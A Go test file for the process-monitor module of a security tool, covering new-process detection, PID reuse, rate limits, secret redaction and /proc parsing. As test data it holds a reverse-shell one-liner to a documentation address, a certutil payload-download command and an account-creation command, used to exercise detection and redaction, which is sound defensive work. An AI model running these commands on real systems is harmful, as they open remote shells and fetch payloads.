package runtime

import (
	"bufio"
	"context"
	"encoding/binary"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	goruntime "runtime"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/1sec-project/1sec/internal/core"
)

const childMarker = "ONESEC_PROCESS_MONITOR_CHILD"

func TestMain(m *testing.M) {
	if os.Getenv(childMarker) == "1" {
		fmt.Println("ready")
		_, _ = bufio.NewReader(os.Stdin).ReadString('\n') // ends when the test closes stdin
		os.Exit(0)
	}
	// Only the live tests watch the real computer. The others bring their own events.
	if os.Getenv("ONESEC_TEST_LIVE_CONNECTOR") == "" {
		processMonitorDefault = false
	}
	os.Exit(runOutsideOpenFolders(m))
}

// runOutsideOpenFolders moves the folders of the tests out of /tmp and its like.
// Anybody can write there, so the module judges files in such places harder.
func runOutsideOpenFolders(m *testing.M) int {
	if home, err := os.UserHomeDir(); err == nil {
		if dir, err := os.MkdirTemp(home, ".1sec-test-"); err == nil {
			defer os.RemoveAll(dir)
			for _, name := range []string{"TMPDIR", "TMP", "TEMP"} {
				_ = os.Setenv(name, dir)
			}
		}
	}
	return m.Run()
}

var shippedDefault = processMonitorDefault

type fakeProcesses struct {
	entries   []processEntry
	details   map[uint32]processDetail
	err       error
	truncated bool
}

func (f *fakeProcesses) snapshot(int) (processSnapshot, error) {
	return processSnapshot{entries: f.entries, truncated: f.truncated}, f.err
}
func (f *fakeProcesses) detail(e processEntry) processDetail { return f.details[e.pid] }

func at(second int) time.Time { return time.Date(2026, 12, 24, 8, 0, second, 0, time.UTC) }

func fakeSensor(t *testing.T, source *fakeProcesses, perMin int) (*processSensor, *[]*core.SecurityEvent) {
	t.Helper()
	s := newProcessSensor(source, processSettings{interval: time.Second, perMin: perMin}, "host-a")
	s.now = func() time.Time { return at(30) }
	events := &[]*core.SecurityEvent{}
	s.emit = func(local, _ *core.SecurityEvent) { *events = append(*events, local) }
	if err := s.baseline(); err != nil {
		t.Fatal(err)
	}
	return s, events
}

func TestProcessSensorReportsOnlyNewProcesses(t *testing.T) {
	source := &fakeProcesses{entries: []processEntry{{1, 0, at(0), "init"}, {50, 1, at(1), "nginx"}}, details: map[uint32]processDetail{}}
	s, events := fakeSensor(t, source, 10)
	if s.status.Baseline != 2 || s.status.State != "observed" || len(*events) != 0 {
		t.Fatalf("baseline must be counted, not reported: %+v", s.status)
	}
	s.poll(context.Background())
	if len(*events) != 0 {
		t.Fatal("unchanged processes were reported as new")
	}
	source.entries = append(source.entries, processEntry{60, 50, at(5), "sh"})
	source.details[60] = processDetail{path: "/bin/dash", commandLine: "sh -c id", uid: "33"}
	s.poll(context.Background())
	s.poll(context.Background())
	if len(*events) != 1 {
		t.Fatalf("got %d events, want exactly one", len(*events))
	}
	e := (*events)[0]
	for key, want := range map[string]interface{}{
		"process_name": "sh", "parent_process": "nginx", "process_id": "60", "parent_process_id": "50",
		"command_line": "sh -c id", "host_id": "host-a", "process_uid": "33", "dropped_events": 0,
		"process_start_time": "2026-12-24T08:00:05Z", "executable_path": "/bin/dash",
	} {
		if e.Details[key] != want {
			t.Errorf("%s = %v, want %v", key, e.Details[key], want)
		}
	}
	if e.Type != "process_start" || !e.ObservationOnly || len(core.ValidateEvent(e)) != 0 {
		t.Fatalf("not a canonical observation event: %+v", e)
	}
}

func TestProcessSensorSeparatesReusedPID(t *testing.T) {
	source := &fakeProcesses{entries: []processEntry{{50, 1, at(1), "job"}, {70, 1, at(1), "old"}}}
	s, events := fakeSensor(t, source, 10)
	// 50 is reused by an identically named process; 70 is reused after 80 started,
	// so it cannot be the parent of 80.
	source.entries = []processEntry{{50, 1, at(9), "job"}, {70, 1, at(12), "impostor"}, {80, 70, at(10), "child"}}
	s.poll(context.Background())
	if len(*events) != 3 {
		t.Fatalf("PID reuse hid a new process: %d events", len(*events))
	}
	if parent, ok := (*events)[2].Details["parent_process"]; ok {
		t.Fatalf("a later process was named as parent: %v", parent)
	}
}

func TestProcessSensorUnreadableIsNotNewOrHealthy(t *testing.T) {
	source := &fakeProcesses{entries: []processEntry{{50, 1, at(1), "svc"}, {51, 1, time.Time{}, "guarded"}}}
	s, events := fakeSensor(t, source, 10)
	if s.status.Unreadable != 1 || s.status.State != "degraded" || s.status.Reason != "some_processes_unreadable" {
		t.Fatalf("unreadable process was not disclosed: %+v", s.status)
	}
	source.entries = []processEntry{{50, 1, time.Time{}, "svc"}, {51, 1, at(1), "guarded"}}
	s.poll(context.Background())
	source.entries = []processEntry{{50, 1, at(1), "svc"}, {51, 1, at(1), "guarded"}}
	s.poll(context.Background())
	if len(*events) != 0 || s.status.State != "observed" {
		t.Fatalf("a change in readability was reported as a new process: %d, %+v", len(*events), s.status)
	}
}

func TestProcessSensorKeepsTableAcrossFailedPoll(t *testing.T) {
	source := &fakeProcesses{entries: []processEntry{{50, 1, at(1), "svc"}}}
	s, events := fakeSensor(t, source, 10)
	var reasons []string
	s.degraded = func(reason string) { reasons = append(reasons, reason) }
	source.err = errors.New("denied")
	s.poll(context.Background())
	s.poll(context.Background())
	if s.status.State != "degraded" || s.status.FailedPolls != 2 || len(reasons) != 1 {
		t.Fatalf("failed poll not disclosed once: %+v %v", s.status, reasons)
	}
	source.err, source.entries = nil, append(source.entries, processEntry{60, 50, at(5), "new"})
	s.poll(context.Background())
	if len(*events) != 1 || s.status.State != "observed" {
		t.Fatalf("recovery lost or invented starts: %d %+v", len(*events), s.status)
	}
}

func TestProcessSensorBoundsEventRate(t *testing.T) {
	source := &fakeProcesses{}
	s, events := fakeSensor(t, source, 5)
	for pid := uint32(100); pid < 120; pid++ {
		source.entries = append(source.entries, processEntry{pid, 1, at(5), "burst"})
	}
	s.poll(context.Background())
	if len(*events) != 5 || s.status.Dropped != 15 || s.status.Reason != "process_starts_dropped" || (*events)[0].Details["dropped_events"] != 15 {
		t.Fatalf("burst not bounded and counted: %d %+v", len(*events), s.status)
	}
	s.now = func() time.Time { return at(30).Add(time.Minute) }
	source.entries = append(source.entries, processEntry{200, 1, at(40), "later"})
	s.poll(context.Background())
	if len(*events) != 10 || (*events)[5].Details["process_name"] != "later" || s.status.Dropped != 15 || s.status.State != "degraded" {
		t.Fatalf("next minute must report again while the loss stays visible: %d %+v", len(*events), s.status)
	}
}

func TestProcessSettings(t *testing.T) {
	if cfg, err := parseProcessSettings(map[string]interface{}{"process_poll_seconds": 5}); err != nil || cfg.enabled != processMonitorDefault || cfg.chosen {
		t.Fatalf("the sensor is on by default only on Linux: %+v %v", cfg, err)
	}
	cfg, err := parseProcessSettings(map[string]interface{}{"process_monitor": true})
	if err != nil || !cfg.enabled || cfg.interval != 2*time.Second || cfg.perMin != map[bool]int{true: 6000, false: 600}[processMonitorDefault] {
		t.Fatalf("defaults: %+v %v", cfg, err)
	}
	for _, bad := range []map[string]interface{}{
		{"process_monitor": "yes"},
		{"process_monitor": true, "process_poll_seconds": 0},
		{"process_monitor": true, "process_poll_seconds": 61},
		{"process_monitor": true, "process_poll_seconds": 1.5},
		{"process_monitor": true, "process_max_events_per_minute": 6001},
		{"process_monitor": true, "process_max_events_per_minute": nil},
	} {
		w, config := New(), core.DefaultConfig()
		mod := config.Modules[ModuleName]
		mod.Settings = bad
		config.Modules[ModuleName] = mod
		if err := w.Start(context.Background(), nil, nil, config); err == nil {
			_ = w.Stop()
			t.Errorf("accepted %v", bad)
		}
	}
}

func TestProcessSensorDefault(t *testing.T) {
	for _, on := range []bool{true, false} {
		old := processMonitorDefault
		processMonitorDefault = on
		cfg, err := parseProcessSettings(nil)
		off, offErr := parseProcessSettings(map[string]any{"process_monitor": false, "autostart_watch": false})
		processMonitorDefault = old
		if err != nil || cfg.enabled != on || cfg.kernel != on || cfg.files != on || cfg.chosen || offErr != nil || off.enabled || off.kernel || off.files {
			t.Fatalf("on=%v: %+v %+v %v %v", on, cfg, off, err, offErr)
		}
	}
	if shippedDefault != (goruntime.GOOS == "linux") {
		t.Fatal("only Linux watches programs without a setting")
	}
	w := startedModule(t)
	defer w.Stop()
	if got := w.ProcessMonitorStatus(); w.processes != nil || got != (ProcessMonitorStatus{State: "not_configured"}) {
		t.Fatalf("sensor ran without a setting: %+v", got)
	}
}

// Starts only a copy of this test program and observes it through the real
// operating system reader and the module's own detection.
func TestProcessSensorObservesRealChild(t *testing.T) {
	if _, err := newProcessSource(); err != nil {
		t.Skip(err)
	}
	w, cp, config := New(), makeCapturingPipeline(), core.DefaultConfig()
	mod := config.Modules[ModuleName]
	mod.Settings = map[string]interface{}{"process_monitor": true, "process_poll_seconds": 1, "realtime_enabled": false}
	config.Modules[ModuleName] = mod
	if err := w.Start(context.Background(), nil, cp.pipeline, config); err != nil {
		t.Fatal(err)
	}
	stopped := false
	defer func() {
		if !stopped {
			_ = w.Stop()
		}
	}()
	if status := w.ProcessMonitorStatus(); status.Baseline < 2 {
		t.Fatalf("baseline saw %d processes", status.Baseline)
	}

	child := exec.Command(os.Args[0], "/dev/tcp/192.0.2.1/4444", "0>&1", "--password=hunter2")
	child.Env = append(os.Environ(), childMarker+"=1")
	in, err := child.StdinPipe()
	if err != nil {
		t.Fatal(err)
	}
	out, err := child.StdoutPipe()
	if err != nil {
		t.Fatal(err)
	}
	if err := child.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { _ = in.Close(); _ = child.Wait() }()
	if line, err := bufio.NewReader(out).ReadString('\n'); err != nil {
		t.Fatalf("child did not start: %q %v", line, err)
	}

	pid := fmt.Sprint(child.Process.Pid)
	var found *core.Alert
	for deadline := time.Now().Add(15 * time.Second); found == nil && time.Now().Before(deadline); time.Sleep(50 * time.Millisecond) {
		cp.mu.Lock()
		for _, alert := range cp.alerts {
			if alert.Type == "reverse_shell" && alert.Metadata["reported_process_id"] == pid {
				found = alert
			}
		}
		cp.mu.Unlock()
	}
	if found == nil {
		t.Fatalf("child %s was not observed: %+v", pid, w.ProcessMonitorStatus())
	}
	if strings.Contains(found.Description, "hunter2") || !strings.Contains(found.Description, "/dev/tcp/") {
		t.Errorf("alert text leaks a secret or lost its evidence: %s", found.Description)
	}
	if !found.ObservationOnly {
		t.Error("a polled PID must not authorize a response")
	}
	if path, _ := found.Metadata["affected_path"].(string); !strings.EqualFold(filepath.Base(path), filepath.Base(os.Args[0])) {
		t.Errorf("executable path = %q", path)
	}
	stopped = true
	_ = w.Stop()
	if state := w.ProcessMonitorStatus().State; state != "stopped" {
		t.Errorf("state after stop = %s", state)
	}
}

func TestSharedEventNeverHoldsCommandLine(t *testing.T) {
	s := newProcessSensor(&fakeProcesses{}, processSettings{interval: time.Second, perMin: 1}, "h")
	local, shared := s.events(processEntry{9, 1, at(1), "app\x1b[2J\n"}, processDetail{commandLine: "app --token xyzzy"}, nil, 0)
	if local.Details["command_line"] != "app --token xyzzy" {
		t.Fatal("local checks need the full command line")
	}
	data, _ := shared.Marshal()
	if strings.Contains(string(data), "xyzzy") || shared.ID != local.ID {
		t.Fatalf("stored event leaks the command line: %s", data)
	}
	if name := shared.Details["process_name"].(string); strings.ContainsAny(name, "\x1b\n") {
		t.Fatalf("control characters kept: %q", name)
	}
}

func TestRedactCommandLine(t *testing.T) {
	for _, line := range []string{
		`app --password=S3CRET`, `app --password S3CRET`, `app --password "S3CRET S3CRET"`, `app /apikey:S3CRET`,
		`curl -H "Authorization: Bearer S3CRET" https://x`, `curl -u bob:S3CRET https://x`, `git clone https://bob:S3CRET@host/r`,
		`curl -ubob:S3CRET https://x`, `curl -u"bob:S3CRET" https://x`, `git clone https://bob:S3C/S3CRET@host/r`, `mysql -pS3CRET db`, `mysql -pSECRET db`, `sshpass -p SECRET ssh h`,
		`env AWS_SECRET_ACCESS_KEY=S3CRET app`, `app --db-token S3CRET`, `net user bob S3CRET /add`,
		`app '{"client_secret":"S3CRET"}'`, `app S3CRETabcdefghijklmnopqrstuvwxyz`,
		strings.Repeat("a ", 1000) + "--password=" + strings.Repeat("x", 100) + "S3CRET",
	} {
		event := core.NewSecurityEvent("t", "process_start", core.SeverityInfo, "")
		event.Source = processMonitorSource
		if got := shownCommandLine(event, line); strings.Contains(got, "S3C") || strings.Contains(got, "SECRET ") || strings.HasSuffix(got, "SECRET") {
			t.Errorf("%q -> %q", line, got)
		}
	}
	for _, line := range []string{`ssh -p 8080 host`, `powershell -path C:\a -nop`, `certutil.exe -urlcache -split -f http://a/a.exe`, `certutil -user -store`, `bash -i >& /dev/tcp/192.0.2.1/44 0>&1`} {
		if got := core.RedactCommandLine(line); got != line {
			t.Errorf("%q changed to %q", line, got)
		}
	}
	other := core.NewSecurityEvent("t", "process_start", core.SeverityInfo, "")
	if got := shownCommandLine(other, "app --password=x"); got != "app --password=x" {
		t.Errorf("existing event sources changed: %q", got)
	}
}

func writeProc(t *testing.T, root string, pid int, stat string, files map[string]string) {
	t.Helper()
	dir := filepath.Join(root, fmt.Sprint(pid))
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	if stat != "" {
		files["stat"] = stat
	}
	for name, body := range files {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
}

func procStat(pid int, name string, ppid int, flags, ticks uint64) string {
	return fmt.Sprintf("%d (%s) S %d 1 1 0 -1 %d 0 0 0 0 0 0 0 0 20 0 1 0 %d 1000 10 18446744073709551615\n", pid, name, ppid, flags, ticks)
}

func TestProcfsFixture(t *testing.T) {
	root := t.TempDir()
	if err := os.WriteFile(filepath.Join(root, "stat"), []byte("cpu 1 2\nbtime 1700000000\nprocesses 5\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	writeProc(t, root, 1, procStat(1, "init", 0, 0, 0), map[string]string{})
	writeProc(t, root, 2, procStat(2, "kthreadd", 0, kernelThreadFlag, 0), map[string]string{})
	writeProc(t, root, 40, procStat(40, "a) R 9 (b", 1, 0, 250), map[string]string{
		"cmdline": "a\x00--name\x00two words\x00", "status": "Name:\ta\nUid:\t1000\t0\t0\t0\n"})
	writeProc(t, root, 41, "41 (broken", map[string]string{})
	writeProc(t, root, 42, "", map[string]string{"cmdline": "gone"}) // ended: no stat
	source, err := newProcfsSource(root)
	if err != nil {
		t.Fatal(err)
	}
	snap, err := source.snapshot(100)
	if err != nil || snap.hidden || snap.truncated || len(snap.entries) != 3 {
		t.Fatalf("snapshot %+v %v", snap, err)
	}
	entry := snap.entries[1]
	if want := (processEntry{40, 1, time.Unix(1700000002, 5e8).UTC(), "a) R 9 (b"}); entry != want {
		t.Fatalf("got %+v want %+v", entry, want)
	}
	if broken := snap.entries[2]; broken.pid != 41 || !broken.started.IsZero() {
		t.Fatalf("unparsable process was not kept as unreadable: %+v", broken)
	}
	if d := source.detail(entry); d.commandLine != "a --name two words" || d.uid != "0" || d.cut {
		t.Fatalf("detail %+v", d)
	}
	entry.started = entry.started.Add(time.Second)
	if d := source.detail(entry); d != (processDetail{}) {
		t.Fatalf("details of a reused PID were returned: %+v", d)
	}
	if snap, _ := source.snapshot(1); !snap.truncated || len(snap.entries) != 1 {
		t.Fatalf("limit ignored: %+v", snap)
	}
	if err := os.RemoveAll(filepath.Join(root, "1")); err != nil {
		t.Fatal(err)
	}
	if snap, _ := source.snapshot(100); !snap.hidden {
		t.Fatal("hidden processes were not disclosed")
	}
	if _, err := newProcfsSource(t.TempDir()); err == nil {
		t.Fatal("missing /proc/stat accepted")
	}
}

func TestProcParsersRejectHostileInput(t *testing.T) {
	for _, line := range []string{"", "(", ")(", "1 (x)", "x (y) S 1", procStat(1, "x", 1, 0, 1)[:20], strings.Repeat("(", 5000)} {
		if _, _, _, err := parseProcStat(line); err == nil {
			t.Errorf("accepted %.40q", line)
		}
	}
	if line, cut := joinArguments(make([]byte, maxCommandLineBytes+1)); line != "" || !cut {
		t.Errorf("oversized command line: %d %t", len(line), cut)
	}
	if uid := parseStatusUID("Uid:\tx\ty\tz\tw\n"); uid != "" {
		t.Errorf("uid %q", uid)
	}
	args := binary.LittleEndian.AppendUint32(nil, 2)
	args = append(args, "/bin/app\x00\x00\x00app\x00-v\x00SECRET_ENV=1\x00"...)
	if path, line, _ := parseProcArgs(args); path != "/bin/app" || line != "app -v" {
		t.Errorf("procargs: %q %q", path, line)
	}
	binary.LittleEndian.PutUint32(args, 1<<31)
	if _, line, _ := parseProcArgs(args); strings.Contains(line, "SECRET_ENV") {
		t.Errorf("environment leaked: %q", line)
	}
	for _, raw := range [][]byte{nil, {1, 0, 0, 0}, {1, 0, 0, 0, 'x'}, {1, 0, 0, 0, 0}} {
		if _, line, _ := parseProcArgs(raw); line != "" {
			t.Errorf("%v gave %q", raw, line)
		}
	}
}

func BenchmarkProcessPoll(b *testing.B) {
	source, err := newProcessSource()
	if err != nil {
		b.Skip(err)
	}
	s := newProcessSensor(source, processSettings{interval: time.Second, perMin: 1}, "h")
	if err := s.baseline(); err != nil {
		b.Fatal(err)
	}
	b.ReportAllocs()
	for b.Loop() {
		s.poll(context.Background())
	}
	b.ReportMetric(float64(s.status.Tracked), "processes")
	b.ReportMetric(float64(s.status.Unreadable), "unreadable")
	goruntime.KeepAlive(s)
}

func TestScriptsOfProjectsAreNotBreakIns(t *testing.T) {
	const npm = `"C:\Program Files\nodejs\node.exe" "C:\Program Files\nodejs/node_modules/npm/bin/npm-cli.js" run build`
	source := &fakeProcesses{entries: []processEntry{{50, 1, at(1), "node.exe"}, {51, 1, at(1), "node.exe"}}}
	source.details = map[uint32]processDetail{50: {commandLine: npm}, 51: {commandLine: `node server.js C:\x\npm-cli.js`},
		60: {commandLine: "cmd.exe /d /s /c node scripts/build.mjs"}, 61: {commandLine: "cmd.exe /d /s /c whoami"}}
	s, events := fakeSensor(t, source, 10)
	source.entries = append(source.entries, processEntry{60, 50, at(5), "cmd.exe"}, processEntry{61, 51, at(5), "cmd.exe"})
	var locals []*core.SecurityEvent
	s.emit = func(local, shared *core.SecurityEvent) {
		locals, *events = append(locals, local), append(*events, shared)
	}
	s.poll(context.Background())
	if len(locals) != 2 {
		t.Fatalf("%d events", len(locals))
	}
	for i, quiet := range []bool{true, false} {
		d := locals[i].Details
		if got := packageScript(fmt.Sprint(d["process_name"]), fmt.Sprint(d["parent_process"]), fmt.Sprint(d["parent_command_line"])); got != quiet {
			t.Errorf("%v from %v: package script = %v", d["command_line"], d["parent_command_line"], got)
		}
		if _, ok := (*events)[i].Details["parent_command_line"]; ok {
			t.Error("a command line reached the stored copy")
		}
	}
	for command, want := range map[string]bool{
		npm: true, `node /usr/lib/node_modules/npm/bin/npm-cli.js test`: true, `/usr/bin/node /home/a/.cache/node/corepack/v1/pnpm/9.0.0/bin/pnpm.cjs build`: true,
		`node C:\app\server.js`: false, `node -e "require('child_process')" npm-cli.js`: false, "": false, `node /srv/evilnpm-cli.js`: false,
	} {
		if packageScript("cmd.exe", "node.exe", command) != want {
			t.Errorf("%q: want %v", command, want)
		}
	}
	if packageScript("cmd.exe", "w3wp.exe", npm) {
		t.Error("another parent was excused")
	}
}

func TestOnlyTheBashOfWindowsIsATrick(t *testing.T) {
	pm := NewProcessMonitor()
	for command, want := range map[string]bool{
		`"C:\Program Files\Git\bin\..\usr\bin\bash.exe" -c "grep wsl notes.txt"`: false,
		`/bin/bash -c "grep wsl notes.txt"`:                                      false,
		`C:\Windows\System32\bash.exe -c "wsl payload"`:                          true,
		`bash.exe -c "wsl /usr/bin/bash.exe payload"`:                            true,
	} {
		if got := pm.IsLOLBin("bash.exe", command, "cmd.exe").Detected; got != want {
			t.Errorf("%s: %v", command, got)
		}
	}
}

func TestOwnKeyIsNoIncident(t *testing.T) {
	cfg := core.DefaultConfig()
	if own := findOwnFiles(cfg, []string{t.TempDir()}); !slices.Contains(own.dirs, core.LocalKeyFolder()) {
		t.Fatalf("every start would report the new key: %v", own.dirs)
	}
}
